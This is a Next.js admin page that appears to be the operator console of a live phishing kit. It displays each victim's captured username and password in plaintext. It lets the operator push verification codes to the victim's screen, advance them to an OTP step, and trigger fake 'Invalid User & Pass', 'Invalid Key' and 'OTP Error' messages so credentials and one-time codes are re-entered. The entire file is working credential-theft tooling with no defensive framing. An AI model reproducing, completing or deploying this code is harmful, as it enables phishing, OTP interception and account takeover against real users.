"use client";

import { useEffect, useState } from "react";
import Link from "next/link";
import {
  Send,
  Trash2,
  ExternalLink,
  CheckCircle2,
  Clock,
  User,
  KeyRound,
  AlertCircle,
  ArrowRight,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import {
  clearDigit,
  sendAdminCommand,
  sendDigit,
  subscribeDigitData,
  type AdminCommand,
  type DigitHistoryItem,
  type DigitState,
  type UserSessionState,
} from "@/lib/digit-sync";

export default function AdminPage() {
  const [input, setInput] = useState("");
  const [current, setCurrent] = useState<DigitState>({ digit: null, updatedAt: null });
  const [history, setHistory] = useState<DigitHistoryItem[]>([]);
  const [session, setSession] = useState<UserSessionState>({
    userId: "",
    password: "",
    step: "id",
    adminCommand: "none",
    adminCommandAt: null,
    updatedAt: null,
  });
  const [submitting, setSubmitting] = useState(false);
  const [feedback, setFeedback] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    return subscribeDigitData((data) => {
      setCurrent(data.current);
      setHistory(data.history);
      if (data.session) {
        setSession(data.session);
      }
    });
  }, []);

  const showFeedback = (msg: string) => {
    setFeedback(msg);
    setTimeout(() => setFeedback(null), 2500);
  };

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setInput(e.target.value);
  };

  const handleSend = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!input.trim() || submitting) return;

    setSubmitting(true);
    setError(null);
    try {
      const data = await sendDigit(input.trim());
      setCurrent(data.current);
      setHistory(data.history);
      if (data.session) setSession(data.session);
      setInput("");
      showFeedback(`Sent ${input.trim()} to user`);
    } catch {
      setError("Failed to save digit");
    } finally {
      setSubmitting(false);
    }
  };

  const handleClear = async () => {
    if (submitting) return;
    setSubmitting(true);
    setError(null);
    try {
      const data = await clearDigit();
      setCurrent(data.current);
      setHistory(data.history);
      if (data.session) setSession(data.session);
      showFeedback("Cleared digit");
    } catch {
      setError("Failed to clear digit");
    } finally {
      setSubmitting(false);
    }
  };

  const handleCommand = async (command: AdminCommand, label: string) => {
    if (submitting) return;
    setSubmitting(true);
    setError(null);
    try {
      const data = await sendAdminCommand(command);
      if (data.session) setSession(data.session);
      showFeedback(`Sent "${label}" to user`);
    } catch {
      setError("Failed to send command");
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <main className="min-h-screen bg-slate-50 flex items-center justify-center p-4">
      <div className="w-full max-w-lg bg-white rounded-2xl shadow-sm border border-slate-200 p-6 space-y-6">
        <div className="flex items-start justify-between gap-3">
          <div>
            <span className="inline-block text-xs font-semibold uppercase tracking-wider text-indigo-600 bg-indigo-50 px-2.5 py-1 rounded-full">
              Admin Panel
            </span>
            <h1 className="text-xl font-semibold text-slate-900 mt-2">
              Control User Flow &amp; Credentials
            </h1>
            <p className="text-sm text-slate-500 mt-0.5">
              View submitted User ID &amp; Password, send key digits, or trigger errors.
            </p>
          </div>
          <Link
            href="/"
            target="_blank"
            className="inline-flex items-center gap-1.5 text-xs font-medium text-slate-600 hover:text-slate-900 border border-slate-200 rounded-lg px-2.5 py-1.5 hover:bg-slate-50 transition-colors shrink-0"
          >
            Open User
            <ExternalLink className="w-3.5 h-3.5" />
          </Link>
        </div>

        {/* User Credentials Card */}
        <div className="rounded-xl bg-slate-900 text-white p-4 space-y-3">
          <div className="flex items-center justify-between">
            <span className="text-xs font-semibold uppercase tracking-wider text-slate-400">
              User Submitted Details
            </span>
            <span className="text-[11px] px-2 py-0.5 rounded-full bg-white/10 text-emerald-300 font-medium">
              Step: {session.step || "id"}
            </span>
          </div>

          <div className="grid grid-cols-2 gap-3">
            <div className="rounded-lg bg-white/10 p-3">
              <div className="flex items-center gap-1.5 text-[11px] uppercase tracking-wider text-slate-300">
                <User className="w-3.5 h-3.5" />
                Username / ID
              </div>
              <div className="mt-1 font-mono text-base font-semibold tracking-wider break-all">
                {session.userId || "—"}
              </div>
            </div>

            <div className="rounded-lg bg-white/10 p-3">
              <div className="flex items-center gap-1.5 text-[11px] uppercase tracking-wider text-slate-300">
                <KeyRound className="w-3.5 h-3.5" />
                Password
              </div>
              <div className="mt-1 font-mono text-base font-semibold tracking-wider break-all">
                {session.password || "—"}
              </div>
            </div>
          </div>
        </div>

        {/* Send Key Code Form */}
        <form onSubmit={handleSend} className="space-y-3">
          <div>
            <label
              htmlFor="digit-input"
              className="block text-sm font-medium text-slate-700 mb-1.5"
            >
              Send Key Code (shows as {input || "F14"} on User)
            </label>
            <Input
              id="digit-input"
              type="text"
              inputMode="text"
              placeholder="e.g. F14 or 4829"
              value={input}
              onChange={handleInputChange}
              className="text-lg tracking-widest font-mono h-11"
              autoFocus
            />
          </div>

          <div className="flex gap-2">
            <Button
              type="submit"
              className="flex-1 h-10"
              disabled={!input.trim() || submitting}
            >
              <Send className="w-4 h-4" />
              Send Digit
            </Button>
            <Button
              type="button"
              variant="outline"
              className="h-10"
              onClick={handleClear}
              disabled={!current.digit || submitting}
            >
              <Trash2 className="w-4 h-4" />
              Clear
            </Button>
          </div>
        </form>

        {/* Approve / Next Step + 3 Error Buttons */}
        <div className="space-y-2.5">
          <div className="text-xs font-medium text-slate-500 uppercase tracking-wider">
            User Screen Actions
          </div>

          <Button
            type="button"
            className="w-full h-10 bg-emerald-600 hover:bg-emerald-700 text-white"
            disabled={submitting}
            onClick={() => handleCommand("next", "Next Screen")}
          >
            <ArrowRight className="w-4 h-4" />
            Approve / Go to Next Screen (OTP or Done)
          </Button>

          <div className="grid grid-cols-1 sm:grid-cols-3 gap-2 pt-1">
            <Button
              type="button"
              variant="destructive"
              className="h-10 text-xs"
              disabled={submitting}
              onClick={() =>
                handleCommand("invalid_credentials", "Invalid Username & Password")
              }
            >
              <AlertCircle className="w-3.5 h-3.5 shrink-0" />
              Invalid User &amp; Pass
            </Button>

            <Button
              type="button"
              variant="destructive"
              className="h-10 text-xs"
              disabled={submitting}
              onClick={() => handleCommand("invalid_key", "Invalid Key")}
            >
              <AlertCircle className="w-3.5 h-3.5 shrink-0" />
              Invalid Key
            </Button>

            <Button
              type="button"
              variant="destructive"
              className="h-10 text-xs"
              disabled={submitting}
              onClick={() => handleCommand("otp_error", "OTP Error")}
            >
              <AlertCircle className="w-3.5 h-3.5 shrink-0" />
              OTP Error
            </Button>
          </div>

          {feedback && (
            <p className="flex items-center gap-1.5 text-xs font-medium text-emerald-600 pt-1">
              <CheckCircle2 className="w-3.5 h-3.5" />
              {feedback}
            </p>
          )}
          {error && <p className="text-xs font-medium text-red-600">{error}</p>}
        </div>

        {/* History */}
        {history.length > 0 && (
          <div className="space-y-2">
            <div className="flex items-center gap-1.5 text-xs font-medium text-slate-500 uppercase tracking-wider">
              <Clock className="w-3.5 h-3.5" />
              Recent Sent Digits
            </div>
            <ul className="divide-y divide-slate-100 border border-slate-200 rounded-xl overflow-hidden">
              {history.map((item) => (
                <li
                  key={item.id}
                  className="flex items-center justify-between px-3 py-2 text-sm bg-white"
                >
                  <span className="font-mono font-semibold text-slate-800 tracking-wider">
                    {item.digit}
                  </span>
                  <span className="text-xs text-slate-400">
                    {new Date(item.sentAt).toLocaleTimeString()}
                  </span>
                </li>
              ))}
            </ul>
          </div>
        )}
      </div>
    </main>
  );
}
